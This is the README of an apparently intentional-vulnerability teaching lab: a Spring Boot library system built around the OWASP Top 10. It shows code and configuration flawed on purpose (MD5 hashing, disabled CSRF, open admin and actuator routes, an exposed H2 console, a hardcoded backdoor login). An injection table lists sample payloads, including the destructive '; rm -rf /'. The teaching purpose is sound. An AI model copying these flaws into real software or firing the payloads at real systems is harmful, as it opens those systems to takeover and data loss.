# 📚 OWASP Library Management System - Security Vulnerabilities Laboratory

> ⚠️ **WARNING**: This project contains **intentional security vulnerabilities** for educational purposes.  
> **DO NOT USE IN PRODUCTION ENVIRONMENTS!**

---

## 📖 Table of Contents

1. [Introduction](#-introduction)
2. [What is OWASP?](#-what-is-owasp)
3. [OWASP Top 10 Explained](#-owasp-top-10-explained)
4. [Quick Start](#-quick-start)
5. [Spring Boot Essentials – How a Request Is Handled](#-spring-boot-essentials--how-a-request-is-handled)
6. [Docker – Container Deployment](#-docker--container-deployment)
7. [Test Credentials](#-test-credentials)
7. [Test Credentials](#-test-credentials)
8. [Vulnerability Map](#️-vulnerability-map)
9. [Attack Tutorials](#-attack-tutorials)
10. [How to Fix (Remediation Guide)](#️-how-to-fix-remediation-guide)
11. [Project Structure](#-project-structure)
12. [Glossary](#-glossary)
13. [Additional Resources](#-additional-resources)

---

## 🎯 Introduction

### What is this project?

This project is a **Library Management System** that allows users to:
- Register and authenticate
- Browse the book catalog
- Borrow and return books
- Administrators can manage users and view all loans

However, this application has been **deliberately built with security vulnerabilities** from the OWASP Top 10 list. It serves as a hands-on learning environment for students studying web application security.

### Learning Objectives

By working with this project, students will learn to:

1. **Identify** common security vulnerabilities in web applications
2. **Exploit** these vulnerabilities in a controlled, legal environment
3. **Understand** the real-world impact of each vulnerability
4. **Implement** proper security controls and fixes

### Technology Stack

| Component | Technology |
|-----------|------------|
| Backend Framework | Spring Boot 3.2.5 |
| Programming Language | Java 17 |
| Database | H2 (in-memory) |
| Security Framework | Spring Security |
| Build Tool | Maven |
| API Style | REST (Representational State Transfer) |

---

## 🔐 What is OWASP?

### Definition

**OWASP** stands for **Open Web Application Security Project**. It is a nonprofit foundation that works to improve the security of software. OWASP provides:

- Free, open-source tools and documentation
- Community-led security projects
- Industry-recognized security standards
- Educational resources and training materials

### The OWASP Top 10

The **OWASP Top 10** is a regularly updated document that represents a broad consensus about the most critical security risks to web applications. It is considered the **gold standard** for web application security awareness.

The current version (**2025**) includes:

> **What changed from 2021?** The 2025 edition preserves the same ten risk categories, but reweights them with fresh community survey data collected from hundreds of organisations worldwide (2021–2024). Notable shifts: **A04 Insecure Design** gained further prominence as supply-chain and AI-assisted development introduced new design-level risks; **A06 Vulnerable and Outdated Components** broadened to include transitive dependencies and container base images; **A08 Software and Data Integrity Failures** now explicitly covers AI model tampering and poisoned training data.

| Rank | Code | Vulnerability | Description |
|------|------|--------------|-------------|
| 1 | A01 | Broken Access Control | Failures in enforcing user permissions — still the #1 risk |
| 2 | A02 | Cryptographic Failures | Weak or missing encryption of sensitive data in transit and at rest |
| 3 | A03 | Injection | Untrusted data sent to interpreters (SQL, OS, LDAP, …) |
| 4 | A04 | Insecure Design | Missing or ineffective security controls at the design phase |
| 5 | A05 | Security Misconfiguration | Insecure defaults, unnecessary features, verbose errors |
| 6 | A06 | Vulnerable and Outdated Components | Direct and transitive dependencies with known CVEs |
| 7 | A07 | Identification and Authentication Failures | Broken authentication mechanisms |
| 8 | A08 | Software and Data Integrity Failures | Code/data integrity violations, including CI/CD pipeline attacks |
| 9 | A09 | Security Logging and Monitoring Failures | Insufficient logging and monitoring |
| 10 | A10 | Server-Side Request Forgery (SSRF) | Server fetches attacker-supplied URLs |

---

## 📚 OWASP Top 10 — 2025 Edition Explained

### A01:2025 - Broken Access Control

**What is Access Control?**

Access Control (also called Authorization) is the process of determining what authenticated users are allowed to do. It answers the question: "Does this user have permission to perform this action?"

**What is Broken Access Control?**

Broken Access Control occurs when users can act outside their intended permissions. This includes:

- **Vertical Privilege Escalation**: A regular user gaining admin privileges
- **Horizontal Privilege Escalation**: User A accessing User B's data
- **IDOR (Insecure Direct Object Reference)**: Manipulating object identifiers (like IDs in URLs) to access unauthorized resources

**Real-World Impact:**
- Unauthorized data disclosure
- Data modification or deletion
- Account takeover
- Complete system compromise

---

### A02:2025 - Cryptographic Failures

**What is Cryptography?**

Cryptography is the practice of securing information by transforming it into an unreadable format. It includes:

- **Encryption**: Converting plaintext to ciphertext
- **Hashing**: Creating a fixed-size "fingerprint" of data
- **Digital Signatures**: Verifying authenticity and integrity

**What are Cryptographic Failures?**

This category (formerly known as "Sensitive Data Exposure") covers failures related to cryptography that lead to exposure of sensitive data. Common issues include:

- Using weak algorithms (MD5, SHA1, DES)
- Not encrypting sensitive data
- Using hard-coded encryption keys
- Not using salts for password hashing

**Why is MD5 Dangerous for Passwords?**

MD5 (Message Digest Algorithm 5) was designed for speed, which makes it terrible for passwords:

1. **Too Fast**: Modern GPUs can compute billions of MD5 hashes per second
2. **No Salt**: Identical passwords produce identical hashes
3. **Rainbow Tables**: Pre-computed tables exist with billions of MD5 hashes
4. **Collisions Found**: Different inputs can produce the same hash

**Real-World Impact:**
- Mass password compromise from database leaks
- Identity theft
- Account takeover across multiple services (password reuse)

---

### A03:2025 - Injection

**What is Injection?**

Injection occurs when an attacker can send malicious data to an interpreter as part of a command or query. The interpreter executes the malicious data as code.

**Types of Injection:**

| Type | Target | Example |
|------|--------|---------|
| SQL Injection | Database queries | `' OR '1'='1` |
| NoSQL Injection | NoSQL databases | `{$gt: ''}` |
| LDAP Injection | Directory services | `*)(uid=*))(|(uid=*` |
| OS Command Injection | Operating system | `; rm -rf /` |
| XPath Injection | XML queries | `' or '1'='1` |

**How SQL Injection Works:**

Consider this vulnerable code:
```java
String query = "SELECT * FROM users WHERE name = '" + userInput + "'";
```

If `userInput` is `' OR '1'='1`, the query becomes:
```sql
SELECT * FROM users WHERE name = '' OR '1'='1'
```

Since `'1'='1'` is always true, this returns ALL users!

**Real-World Impact:**
- Complete database extraction
- Data modification or deletion
- Authentication bypass
- In some cases, operating system access

---

### A05:2025 - Security Misconfiguration

**What is Security Misconfiguration?**

Security Misconfiguration happens when security settings are not defined, implemented, or maintained properly. This includes:

- Default credentials left unchanged
- Unnecessary features enabled
- Error messages revealing sensitive information
- Missing security headers
- Outdated software or components

**Common Examples:**

| Misconfiguration | Risk |
|-----------------|------|
| Debug mode in production | Exposes internal information |
| Default admin passwords | Easy unauthorized access |
| Directory listing enabled | Information disclosure |
| Stack traces in responses | Reveals application internals |
| Unnecessary services running | Increased attack surface |

**Real-World Impact:**
- Information disclosure
- System compromise through known default credentials
- Easier exploitation of other vulnerabilities

---

### A07:2025 - Identification and Authentication Failures

**What is Authentication?**

Authentication is the process of verifying that a user is who they claim to be. It answers: "Are you really User X?"

Common authentication methods:
- Username and password
- Multi-factor authentication (MFA)
- Biometrics
- Tokens and certificates

**What are Authentication Failures?**

This category covers weaknesses that allow attackers to compromise authentication mechanisms:

- **Weak Passwords**: Allowing simple, guessable passwords
- **Credential Stuffing**: Not protecting against automated attacks
- **Session Fixation**: Predictable session tokens
- **Missing MFA**: Single-factor authentication for sensitive operations
- **Hardcoded Credentials**: Passwords embedded in source code

**What is a Backdoor?**

A backdoor is a hidden method of bypassing normal authentication. In this project, hardcoded credentials (`superadmin/password`) create a backdoor that:
- Cannot be disabled without code changes
- Is visible to anyone reading the source code
- Provides full admin access

**Real-World Impact:**
- Account takeover
- Unauthorized access
- Identity theft
- Lateral movement in networks

---

### A09:2025 - Security Logging and Monitoring Failures

**What is Security Logging?**

Security logging is the practice of recording security-relevant events for later analysis. Good logging helps:
- Detect attacks in progress
- Investigate security incidents
- Meet compliance requirements
- Provide evidence for forensics

**What are Logging Failures?**

This category covers situations where logging is:
- **Absent**: No logs are generated
- **Insufficient**: Critical events are not logged
- **Insecure**: Sensitive data is logged (passwords!)
- **Not Monitored**: Logs exist but nobody reviews them

**Why Logging Passwords is Dangerous:**

When passwords appear in logs:
1. Anyone with log access can read them
2. Logs are often stored in multiple locations (backup systems, SIEM, etc.)
3. Logs may be retained for years
4. Log aggregation services may be third-party

**Real-World Impact:**
- Delayed or missed attack detection
- Inability to investigate incidents
- Compliance violations (GDPR, PCI-DSS)
- Credential exposure through log access

---

## 🚀 Quick Start

### Prerequisites

Before running this application, ensure you have:

- **Java Development Kit (JDK) 17** or higher
  - Verify with: `java -version`
- **Maven** (included via Maven Wrapper, no separate installation needed)

### Running the Application

```powershell
# Navigate to the project directory
cd "C:\path\to\OWASP"

# Start the application using Maven Wrapper
.\mvnw spring-boot:run

# Alternative: Build and run the JAR
.\mvnw clean package -DskipTests
java -jar target\OWASP-0.0.1-SNAPSHOT.jar
```

### Verifying the Application is Running

Once started, you can access:

| URL | Description |
|-----|-------------|
| http://localhost:8080/api/books | List all books (JSON) |
| http://localhost:8080/h2-console | Database console (VULNERABLE!) |
| http://localhost:8080/actuator | Monitoring endpoints (VULNERABLE!) |

---

## 🧩 Spring Boot Essentials – How a Request Is Handled

> This section is intended for **Master's-degree students in Computer Engineering** who are familiar with object-oriented programming and databases but have **no prior experience with server-side web frameworks**. It explains the fundamental concepts and building blocks of Spring Boot, and walks through the complete lifecycle of an HTTP request inside this project.

---

### 1. What Are Spring and Spring Boot?

#### The Spring Framework

**Spring** is a comprehensive application framework for Java. At its heart it provides:

- **Inversion of Control (IoC)**: the framework creates and manages objects (called *beans*) instead of the developer doing it manually with `new`.
- **Dependency Injection (DI)**: when a class needs a collaborator, the framework *injects* it automatically, so classes stay loosely coupled.

Without Spring you would write:

```java
// Manual wiring — tightly coupled
BookRepository repo = new BookRepository();
BookService service = new BookService(repo);
BookController controller = new BookController(service);
```

With Spring you simply declare the dependency and the framework resolves it:

```java
@Service
public class BookService {

    @Autowired              // ← "Spring, please inject the BookRepository here"
    private BookRepository bookRepository;
}
```

#### Spring Boot

**Spring Boot** is an opinionated layer on top of Spring that removes boilerplate configuration. It gives you:

| Feature | Benefit |
|---------|---------|
| **Auto-configuration** | Sensible defaults (e.g., an embedded Tomcat server, Jackson JSON serialization) are set up for you automatically |
| **Starter POMs** | One dependency such as `spring-boot-starter-web` pulls in everything needed for REST APIs |
| **Embedded server** | No need to install or configure a separate application server – Tomcat runs *inside* the JAR |
| **`application.properties`** | A single file to tune every aspect of the application |

The entry point of a Spring Boot application is a regular `main` method annotated with `@SpringBootApplication`:

```java
// File: OwaspApplication.java
@SpringBootApplication      // Combines three annotations: @Configuration, @EnableAutoConfiguration, @ComponentScan
public class OwaspApplication {
    public static void main(String[] args) {
        SpringApplication.run(OwaspApplication.class, args);  // Boots the IoC container + embedded Tomcat
    }
}
```

When `SpringApplication.run()` executes, the following happens in order:

1. **Component Scan**: Spring recursively scans the package `it.unicas.spring.owasp` (and all sub-packages) for classes annotated with stereotypes (`@Component`, `@Service`, `@Repository`, `@Controller`, `@Configuration`, …).
2. **Bean Creation & DI**: For every discovered class, Spring creates a *singleton* instance and injects its dependencies.
3. **Auto-configuration**: Spring Boot detects the libraries on the classpath (e.g., H2, Spring Security, Actuator) and configures them with sensible defaults.
4. **Embedded Tomcat Start**: An embedded Apache Tomcat HTTP server is started on port **8080** (configurable in `application.properties`).
5. **`CommandLineRunner` Execution**: Any bean implementing `CommandLineRunner` (like `DataInitializer`) is invoked, populating test data.

---

### 2. The Layered Architecture

Spring Boot applications typically follow a **three-layer architecture** (plus a cross-cutting security layer). Each layer has a precise responsibility:

```
┌──────────────────────────────────────────────────────────┐
│                      HTTP CLIENT                         │
│               (Browser, curl, Postman)                   │
└──────────────────────┬───────────────────────────────────┘
                       │  HTTP Request
                       ▼
┌──────────────────────────────────────────────────────────┐
│              EMBEDDED TOMCAT (port 8080)                  │
│           Parses raw HTTP into Java objects               │
└──────────────────────┬───────────────────────────────────┘
                       │  jakarta.servlet.HttpServletRequest
                       ▼
┌──────────────────────────────────────────────────────────┐
│              SECURITY FILTER CHAIN                        │
│  TokenAuthFilter → Spring Security filters → ...         │
│  (authentication, authorization, CSRF, headers)          │
└──────────────────────┬───────────────────────────────────┘
                       │  SecurityContext populated
                       ▼
┌──────────────────────────────────────────────────────────┐
│               DISPATCHER SERVLET                         │
│   Central router – matches URL to @Controller method     │
└──────────────────────┬───────────────────────────────────┘
                       │
                       ▼
┌──────────────────────────────────────────────────────────┐
│           CONTROLLER LAYER  (@RestController)            │
│  Receives HTTP parameters, delegates to Service layer    │
│  e.g. BookController, AuthController                     │
└──────────────────────┬───────────────────────────────────┘
                       │  Java method call
                       ▼
┌──────────────────────────────────────────────────────────┐
│            SERVICE LAYER  (@Service)                     │
│  Contains business logic, orchestrates operations        │
│  e.g. BookService, UserService, LoanService              │
└──────────────────────┬───────────────────────────────────┘
                       │  Java method call
                       ▼
┌──────────────────────────────────────────────────────────┐
│          REPOSITORY LAYER  (@Repository)                 │
│  Translates method calls into SQL via JPA / Hibernate    │
│  e.g. BookRepository, UserRepository                     │
└──────────────────────┬───────────────────────────────────┘
                       │  SQL query
                       ▼
┌──────────────────────────────────────────────────────────┐
│                    DATABASE (H2)                          │
│           Tables: USERS, BOOKS, LOANS                    │
└──────────────────────────────────────────────────────────┘
```

The **response** flows back along the same path in reverse: Database → Repository → Service → Controller → DispatcherServlet → Security Filters → Tomcat → HTTP Response to the client.

---

### 3. Key Concepts and Annotations (with project examples)

#### 3.1 Inversion of Control (IoC) and Dependency Injection (DI)

In traditional programming, *your code* controls the flow: you create objects, call methods, and manage lifecycles. With **IoC**, the *framework* takes control: it creates objects for you, manages their lifecycle, and wires them together.

**Dependency Injection** is the mechanism through which IoC is achieved. Instead of a class looking up its dependencies, the framework *pushes* (injects) them in.

Spring offers three injection styles:

```java
// 1. FIELD INJECTION (used in this project for brevity)
@Service
public class BookService {
    @Autowired
    private BookRepository bookRepository;   // Spring injects the proxy here
}

// 2. CONSTRUCTOR INJECTION (recommended in production code)
@Service
public class BookService {
    private final BookRepository bookRepository;

    public BookService(BookRepository bookRepository) {  // Spring calls this constructor
        this.bookRepository = bookRepository;
    }
}

// 3. SETTER INJECTION (less common)
@Service
public class BookService {
    private BookRepository bookRepository;

    @Autowired
    public void setBookRepository(BookRepository bookRepository) {
        this.bookRepository = bookRepository;
    }
}
```

> **Why does it matter?** DI keeps classes loosely coupled: `BookService` depends on the `BookRepository` *interface*, not on a concrete implementation. This makes testing easier (you can inject a mock) and the architecture more flexible.

#### 3.2 Stereotype Annotations – How Spring Discovers Beans

Spring recognises classes by specific *stereotype annotations*. Each annotation also communicates the role of the class to developers:

| Annotation | Purpose | Used On |
|------------|---------|---------|
| `@Component` | Generic Spring-managed bean | Any class |
| `@Service` | **Business logic** bean — semantically identical to `@Component` | `BookService`, `UserService`, `LoanService` |
| `@Repository` | **Data-access** bean — adds automatic exception translation for SQL errors | `BookRepository`, `UserRepository`, `LoanRepository` |
| `@RestController` | **HTTP endpoint** — combines `@Controller` + `@ResponseBody` (returns JSON) | `BookController`, `AuthController`, `AdminController`, `LoanController` |
| `@Configuration` | Class that declares other beans via `@Bean` methods | `SecurityConfig` |

When the application starts, Spring scans for these annotations and registers each class as a *bean* in its **Application Context** (a large key-value map of bean name → instance).

#### 3.3 `@Configuration` and `@Bean`

Some objects cannot be instantiated by a simple `new` — they need complex setup. For these, you use a `@Configuration` class with `@Bean` factory methods. Spring calls each `@Bean` method exactly once, stores the result in the Application Context, and injects it wherever needed.

From this project's `SecurityConfig.java`:

```java
@Configuration                         // Tells Spring: "this class provides bean definitions"
@EnableWebSecurity                     // Activates Spring Security's web protection
public class SecurityConfig {

    @Bean                              // Spring stores the returned PasswordEncoder in the context
    public PasswordEncoder passwordEncoder() {
        return new Md5PasswordEncoder();   // [VULN A02] — should be BCryptPasswordEncoder
    }

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .csrf(csrf -> csrf.disable())          // [VULN A05]
            .authorizeHttpRequests(auth -> auth
                .anyRequest().permitAll()           // [VULN A01]
            )
            .addFilterBefore(tokenAuthFilter(),
                UsernamePasswordAuthenticationFilter.class);
        return http.build();
    }
}
```

The `passwordEncoder()` bean is later injected into `UserService` — Spring matches by **type** (`PasswordEncoder`):

```java
@Service
public class UserService {
    @Autowired
    private PasswordEncoder passwordEncoder;   // ← receives the Md5PasswordEncoder instance
}
```

---

### 4. The Controller Layer — Handling HTTP Requests

#### 4.1 `@RestController` and `@RequestMapping`

A **controller** is the entry point for HTTP traffic. In Spring, a REST controller:

1. Is annotated with `@RestController` (which means every method's return value is serialized to JSON automatically).
2. Maps URLs to methods using `@RequestMapping` (at class level) and HTTP-method-specific annotations at method level.

```java
@RestController                     // ① This class handles HTTP requests and returns JSON
@RequestMapping("/api/books")       // ② All methods share the base path "/api/books"
public class BookController {

    @Autowired
    private BookService bookService;  // ③ Spring injects the service bean

    @GetMapping                       // ④ GET /api/books  → getAllBooks()
    public List<Book> getAllBooks() {
        return bookService.findAll();
    }

    @GetMapping("/{id}")              // ⑤ GET /api/books/3  → getBook(3)
    public ResponseEntity<Book> getBook(@PathVariable Long id) {
        return bookService.findById(id)
                .map(ResponseEntity::ok)
                .orElse(ResponseEntity.notFound().build());
    }

    @GetMapping("/search")            // ⑥ GET /api/books/search?title=1984
    public List<Book> searchBooks(@RequestParam String title) {
        return bookService.searchByTitle(title);
    }

    @PostMapping                      // ⑦ POST /api/books  (JSON body)
    public ResponseEntity<Book> createBook(@RequestBody Book book) {
        Book saved = bookService.save(book);
        return ResponseEntity.ok(saved);
    }

    @DeleteMapping("/{id}")           // ⑧ DELETE /api/books/3
    public ResponseEntity<?> deleteBook(@PathVariable Long id) {
        bookService.deleteById(id);
        return ResponseEntity.ok(Map.of("message", "Book deleted"));
    }
}
```

#### 4.2 How Parameters Are Bound

| Annotation | Source | Example URL / Header | Method Parameter |
|------------|--------|---------------------|------------------|
| `@PathVariable` | Part of the URL path | `GET /api/books/3` | `@PathVariable Long id` → `3` |
| `@RequestParam` | Query-string key-value pair | `GET /api/books/search?title=1984` | `@RequestParam String title` → `"1984"` |
| `@RequestBody` | Entire JSON request body | `POST /api/auth/login` with `{"username":"admin","password":"admin123"}` | `@RequestBody LoginRequest request` |
| `@RequestHeader` | HTTP header value | Header `X-Auth-Token: abc-123` | `@RequestHeader String token` → `"abc-123"` |

Spring uses the **Jackson** library under the hood to automatically convert (deserialize) JSON to Java objects and vice versa (serialize). For example, when a client sends:

```json
POST /api/auth/login
Content-Type: application/json

{
  "username": "admin",
  "password": "admin123"
}
```

Spring automatically creates a `LoginRequest` object and populates it:

```java
public class LoginRequest {      // This is a DTO (Data Transfer Object)
    private String username;     // ← filled with "admin"
    private String password;     // ← filled with "admin123"
    // getters and setters ...
}
```

#### 4.3 `ResponseEntity` — Controlling the HTTP Response

`ResponseEntity<T>` lets you set the HTTP **status code**, **headers**, and **body** explicitly:

```java
// 200 OK + JSON body
return ResponseEntity.ok(user);

// 404 Not Found + no body
return ResponseEntity.notFound().build();

// 401 Unauthorized + JSON body with error message
return ResponseEntity.status(HttpStatus.UNAUTHORIZED)
        .body(new LoginResponse(null, null, null));

// 400 Bad Request + JSON body
return ResponseEntity.badRequest().body(Map.of("error", "Username already in use"));
```

If you return a plain object (without `ResponseEntity`), Spring defaults to **200 OK**.

---

### 5. The Service Layer — Business Logic

Services contain the **business rules** that are independent of HTTP. They sit between controllers and repositories.

```java
@Service                                    // Registered as a bean by component scan
public class BookService {

    @Autowired
    private BookRepository bookRepository;  // Data access

    @PersistenceContext
    private EntityManager entityManager;    // Low-level JPA access (used for native queries)

    // Business method: find all available books
    public List<Book> findAvailable() {
        return bookRepository.findByAvailableTrue();
    }

    // Business method: save a new book
    public Book save(Book book) {
        return bookRepository.save(book);
    }
}
```

**Why separate Controller from Service?**

| Concern | Controller | Service |
|---------|-----------|---------|
| Knows about HTTP? | ✅ Yes (status codes, headers, JSON) | ❌ No |
| Knows about business rules? | ❌ No (only delegates) | ✅ Yes |
| Reusable from other contexts? | ❌ Tied to REST API | ✅ Can be called from CLI, tests, scheduled jobs |
| Transaction management? | ❌ | ✅ (via `@Transactional`) |

For example, `LoanService.createLoan()` enforces the rule *"a book cannot be loaned if it is not available"*. This rule is the same whether the request comes from a REST API, a web form, or a scheduled batch job.

---

### 6. The Repository Layer — Data Access with JPA

#### 6.1 JPA Entities (`@Entity`)

**JPA** (Jakarta Persistence API) is the standard for Object-Relational Mapping (ORM) in Java. An **entity** is a Java class that maps to a database table:

```java
@Entity                              // "This class maps to a database table"
@Table(name = "books")               // Table name (optional – defaults to class name)
public class Book {

    @Id                              // Primary key
    @GeneratedValue(strategy = GenerationType.IDENTITY)  // Auto-increment
    private Long id;

    private String title;            // → column "title" (VARCHAR)
    private String author;           // → column "author" (VARCHAR)
    private String isbn;             // → column "isbn"   (VARCHAR)
    private boolean available = true;// → column "available" (BOOLEAN)

    // constructors, getters, setters ...
}
```

JPA (via Hibernate, its most popular implementation) automatically creates the `CREATE TABLE books (...)` DDL statement at startup, based on the annotations and field types. The behaviour is controlled by:

```properties
# application.properties
spring.jpa.hibernate.ddl-auto=create-drop   # Create tables on start, drop on stop
```

**Entity relationships** are declared with annotations:

```java
@Entity
@Table(name = "loans")
public class Loan {

    @Id @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;

    @ManyToOne(fetch = FetchType.EAGER)    // Many loans → one user
    @JoinColumn(name = "user_id")          // FK column in LOANS table
    private User user;

    @ManyToOne(fetch = FetchType.EAGER)    // Many loans → one book
    @JoinColumn(name = "book_id")
    private Book book;

    private LocalDate loanDate;
    private LocalDate returnDate;
    private boolean active = true;
}
```

This creates: `LOANS(id, user_id FK→USERS, book_id FK→BOOKS, loan_date, return_date, active)`.

#### 6.2 Spring Data JPA Repositories

A **repository** is an interface that extends `JpaRepository<EntityType, PrimaryKeyType>`. Spring Data JPA **generates the implementation at runtime** — you never write SQL for standard CRUD operations:

```java
@Repository
public interface BookRepository extends JpaRepository<Book, Long> {

    // Spring Data derives the SQL from the method name!
    List<Book> findByAvailableTrue();
    //  → SELECT * FROM books WHERE available = TRUE

    List<Book> findByTitleContainingIgnoreCase(String title);
    //  → SELECT * FROM books WHERE LOWER(title) LIKE LOWER('%' || ? || '%')
}
```

**Method-name query derivation** rules:

| Method Name Fragment | SQL Equivalent |
|---------------------|----------------|
| `findBy` | `SELECT ... WHERE` |
| `ContainingIgnoreCase` | `LIKE '%value%'` (case-insensitive) |
| `True` / `False` | `= TRUE` / `= FALSE` |
| `OrderByTitleAsc` | `ORDER BY title ASC` |
| `And` / `Or` | `AND` / `OR` |

Methods inherited from `JpaRepository` (no code needed):

| Method | SQL Equivalent |
|--------|----------------|
| `findAll()` | `SELECT * FROM books` |
| `findById(Long id)` | `SELECT * FROM books WHERE id = ?` |
| `save(Book b)` | `INSERT INTO books …` or `UPDATE books …` |
| `deleteById(Long id)` | `DELETE FROM books WHERE id = ?` |
| `count()` | `SELECT COUNT(*) FROM books` |

> **Security note**: When you use Spring Data JPA derived queries or `@Query` with named parameters, SQL Injection is **impossible** because parameters are always bound via prepared statements. The vulnerability in this project (`BookService.searchByTitle`) occurs because the developer **bypassed** JPA and wrote a raw SQL string with concatenation.

---

### 7. The Security Filter Chain — Authentication and Authorization

#### 7.1 Servlet Filters — The Concept

An HTTP request in a Java web application passes through a **chain of filters** before reaching the controller. Each filter can:

- Inspect or modify the request/response
- Block the request (e.g., return 401 Unauthorized)
- Pass the request to the next filter via `filterChain.doFilter(request, response)`

```
HTTP Request → Filter 1 → Filter 2 → Filter 3 → ... → DispatcherServlet → Controller
HTTP Response ← Filter 1 ← Filter 2 ← Filter 3 ← ... ← DispatcherServlet ← Controller
```

#### 7.2 Spring Security's Filter Chain

Spring Security inserts **~15 filters** into the servlet filter chain. The most important ones (in order) are:

| Order | Filter | Purpose |
|-------|--------|---------|
| 1 | `SecurityContextPersistenceFilter` | Loads/saves the `SecurityContext` (who is logged in) |
| 2 | `CsrfFilter` | Checks CSRF tokens on state-changing requests (disabled in this project!) |
| 3 | **`TokenAuthFilter`** *(custom)* | Reads `X-Auth-Token` header, validates token, sets `SecurityContext` |
| 4 | `UsernamePasswordAuthenticationFilter` | Handles form-based login (not used here — we use token auth) |
| ... | ... | ... |
| N | `AuthorizationFilter` | Enforces the rules from `.authorizeHttpRequests(...)` |
| N+1 | `ExceptionTranslationFilter` | Converts security exceptions to HTTP 401/403 responses |

#### 7.3 Custom `TokenAuthFilter` — How This Project Authenticates

This project uses a **custom token-based authentication** scheme. The `TokenAuthFilter` runs on every request:

```java
public class TokenAuthFilter extends OncePerRequestFilter {   // Executes once per request

    private final TokenStore tokenStore;
    private final UserRepository userRepository;

    @Override
    protected void doFilterInternal(HttpServletRequest request,
                                    HttpServletResponse response,
                                    FilterChain filterChain) throws ... {

        // ① Read the token from the HTTP header
        String token = request.getHeader("X-Auth-Token");

        // ② If token is present AND valid, populate the SecurityContext
        if (token != null && tokenStore.isValid(token)) {
            tokenStore.getUsernameForToken(token).ifPresent(username -> {
                userRepository.findByUsername(username).ifPresent(user -> {
                    // ③ Create an Authentication object and store it
                    var authorities = List.of(
                        new SimpleGrantedAuthority("ROLE_" + user.getRole().name())
                    );
                    var auth = new UsernamePasswordAuthenticationToken(
                        user, null, authorities
                    );
                    SecurityContextHolder.getContext().setAuthentication(auth);
                });
            });
        }

        // ④ ALWAYS pass the request to the next filter
        filterChain.doFilter(request, response);
    }
}
```

The `TokenStore` is a simple in-memory `ConcurrentHashMap<String, String>` mapping `token → username`. Tokens are generated as random UUIDs on login and **never expire** [VULN A07].

#### 7.4 Authorization Rules

After the filters have established *who* the user is (authentication), the **authorization** rules decide *what* they can access:

```java
// In SecurityConfig.java
.authorizeHttpRequests(auth -> auth
    .requestMatchers("/h2-console/**").permitAll()    // Anyone
    .requestMatchers("/api/admin/**").permitAll()      // Anyone [VULN A01!]
    .requestMatchers("/actuator/**").permitAll()       // Anyone [VULN A05!]
    .anyRequest().permitAll()                          // Anyone [VULN A01!]
)
```

In a secure configuration, these rules would be:

```java
.authorizeHttpRequests(auth -> auth
    .requestMatchers("/api/auth/**").permitAll()                 // Login/register: public
    .requestMatchers(HttpMethod.GET, "/api/books/**").permitAll()// Browse catalog: public
    .requestMatchers("/api/admin/**").hasRole("ADMIN")           // Admin panel: ADMIN only
    .requestMatchers("/actuator/**").hasRole("ADMIN")            // Monitoring: ADMIN only
    .anyRequest().authenticated()                                // Everything else: login required
)
```

#### 7.5 Accessing the Authenticated User in Controllers

Once the `SecurityContext` is populated by the filter, controllers can access the current user:

```java
@PostMapping
public ResponseEntity<?> createLoan(@RequestBody LoanRequest request,
                                    Authentication authentication) {
    // ① Spring injects the Authentication object automatically
    if (authentication == null) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).body("Login required");
    }

    // ② Extract the User entity stored by TokenAuthFilter
    User user = (User) authentication.getPrincipal();

    // ③ Use it in business logic
    Loan loan = loanService.createLoan(user, request.getBookId());
    return ResponseEntity.ok(loan);
}
```

---

### 8. DTOs (Data Transfer Objects)

A **DTO** is a simple Java class that represents the shape of data crossing a boundary (e.g., JSON request/response). DTOs decouple the API contract from internal entities.

This project uses DTOs for requests and responses:

```java
// LoginRequest.java — what the client SENDS
public class LoginRequest {
    private String username;
    private String password;
    // getters and setters
}

// LoginResponse.java — what the server RETURNS
public class LoginResponse {
    private String token;
    private String username;
    private String role;
    // getters and setters
}
```

**Why not use the entity directly?**

| Problem | Without DTO | With DTO |
|---------|-------------|----------|
| Password hash leaks in JSON | ⚠️ `User` entity is serialized with ALL fields, including `password` [VULN A02] | ✅ DTO only contains `username`, `email`, `role` |
| Client sends unexpected fields (e.g., `role`) | ⚠️ Client can set `role=ADMIN` [VULN A07] | ✅ DTO has no `role` field — server always assigns `USER` |
| Internal schema changes break the API | ⚠️ Adding a column changes the JSON output | ✅ DTO is stable; entity changes are internal |

---

### 9. `application.properties` — External Configuration

Spring Boot is configured through a single properties file (or YAML). Every property tunes a different aspect of the application **without changing code**:

```properties
# ── Application identity ──
spring.application.name=OWASP-Biblioteca

# ── Database connection ──
spring.datasource.url=jdbc:h2:mem:biblioteca      # H2 in-memory DB named "biblioteca"
spring.datasource.driver-class-name=org.h2.Driver
spring.datasource.username=sa
spring.datasource.password=                        # Empty password [VULN A05]

# ── JPA / Hibernate ──
spring.jpa.hibernate.ddl-auto=create-drop          # Create tables on startup, drop on shutdown
spring.jpa.show-sql=true                           # Print SQL queries to console (useful for debugging)

# ── H2 Web Console ──
spring.h2.console.enabled=true                     # [VULN A05] Exposes direct DB access!
spring.h2.console.settings.web-allow-others=true   # [VULN A05] Accessible from any IP!

# ── Error responses ──
server.error.include-stacktrace=always             # [VULN A05] Leaks internal details!

# ── Actuator (Monitoring) ──
management.endpoints.web.exposure.include=*        # [VULN A05] All endpoints public!
```

> Properties can be overridden by environment variables, command-line arguments, or profile-specific files (`application-prod.properties`). This is how you separate development and production settings.

---

### 10. Dependency Management with Maven

**Maven** is the build tool that compiles the code, runs tests, and manages library dependencies. The `pom.xml` file is the central configuration:

```xml
<dependencies>
    <!-- Web MVC: Tomcat + Spring MVC + Jackson JSON -->
    <dependency>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-web</artifactId>
    </dependency>

    <!-- JPA + Hibernate + HikariCP connection pool -->
    <dependency>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-data-jpa</artifactId>
    </dependency>

    <!-- Spring Security: filter chain, authentication, authorization -->
    <dependency>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-security</artifactId>
    </dependency>

    <!-- Actuator: /actuator/health, /actuator/env, … -->
    <dependency>
        <groupId>org.springframework.boot</groupId>
        <artifactId>spring-boot-starter-actuator</artifactId>
    </dependency>

    <!-- H2 in-memory database (runtime only) -->
    <dependency>
        <groupId>com.h2database</groupId>
        <artifactId>h2</artifactId>
        <scope>runtime</scope>
    </dependency>
</dependencies>
```

Each **starter** is a meta-dependency that transitively pulls in dozens of libraries. For example, `spring-boot-starter-web` brings:

- **Tomcat** (embedded HTTP server)
